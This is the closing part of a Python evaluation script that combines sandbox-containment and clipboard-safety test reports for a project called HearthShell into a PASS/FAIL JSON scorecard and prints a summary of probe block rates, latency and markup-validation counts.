    h10_report = evaluate_h10()
    total_elapsed_s = round(time.perf_counter() - t_start, 3)

    overall_verdict = (
        "PASS"
        if (h9_report["verdict"] == "PASS" and h10_report["verdict"] == "PASS")
        else "FAIL"
    )

    scorecard: dict[str, Any] = {
        "schema_version": "hearthshell.cycle6_arena_scorecard.v1",
        "cycle": 6,
        "pillar": "E_escape_proof_gui_sandbox_clipboard",
        "hypotheses": ["H9", "H10"],
        "timestamp_utc": datetime.now(timezone.utc).isoformat(),
        "total_eval_seconds": total_elapsed_s,
        "verdicts": {
            "h9_verdict": h9_report["verdict"],
            "h10_verdict": h10_report["verdict"],
            "overall_verdict": overall_verdict,
        },
        "h9_sandbox_containment": h9_report,
        "h10_clipboard_and_gtk3": h10_report,
    }

    args.output.parent.mkdir(parents=True, exist_ok=True)
    args.output.write_text(json.dumps(scorecard, indent=2, ensure_ascii=False), encoding="utf-8")

    # Print concise operator summary
    p_dev = h9_report["live_16_probes_dev_A"]
    p_blind = h9_report["live_16_probes_blind_B"]
    e2e = h9_report["e2e_parity_and_latency"]
    lat = e2e["warm_e2e_latency_with_rust_ms"]
    h10s = h10_report["summary"]

    print("=" * 76)
    print(f"HearthShell Cycle 6 Arena (Pillar E: H9 & H10) — {overall_verdict} ({total_elapsed_s:.2f}s)")
    print("=" * 76)
    print(
        f"[H9] Verdict={h9_report['verdict']} | "
        f"{p_dev['total_probes']} Live Probes: dev_A={p_dev['blocked_count']}/{p_dev['total_probes']} ({p_dev['block_rate_pct']}%), "
        f"blind_B={p_blind['blocked_count']}/{p_blind['total_probes']} ({p_blind['block_rate_pct']}%) | "
        f"Peak RSS={h9_report['peak_worker_rss_mib']:.2f} MiB (<=64 MiB) | "
        f"ASan+UBSan violations={h9_report['c11_asan_ubsan']['violations_count']}"
    )
    print(
        f"[H9] E2E Parity={e2e['parity_exact_matches']}/{e2e['parity_total_cases']} | "
        f"Warm Latency (w/ live Rust): p50={lat['p50_ms']:.2f} ms, p95={lat['p95_ms']:.2f} ms, "
        f"p99={lat['p99_ms']:.2f} ms (<250 ms SLA)"
    )
    print(
        f"[H10] Verdict={h10_report['verdict']} | "
        f"dev_A={h10s['dev_A_pass_rate_pct']}%, dev_B={h10s['dev_B_pass_rate_pct']}%, "
        f"blind_B={h10s['blind_B_pass_rate_pct']}% (var={h10s['blind_variance_pp']} pp)"
    )
    print(
        f"[H10] Pango.parse_markup: {h10s['total_pango_strings_validated']} strings checked, "
        f"{h10s['total_pango_parse_markup_errors']} errors | "
        f"Raw leaks={h10s['total_raw_pango_ansi_bidi_leaks']} | "
        f"Wayland false-clean={h10s['total_wayland_focus_loss_false_cleans']} | "
        f"Unconfirmed T3/T4 copyouts={h10s['total_unconfirmed_dangerous_copyouts']} | "
        f"Benign breakages={h10s['total_benign_workflow_breakages']}"
    )
    for sname, srep in h10_report["splits"].items():
        if srep["failed_scenario_ids"]:
            print(f"  [H10 FAILURES {sname}]: {srep['failed_scenario_ids']}")
            for sc in srep["scenarios"]:
                if not sc["passed"]:
                    print(f"    - {sc['id']}: {sc['failures']}")
    print(f"[Scorecard] Saved to {args.output}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
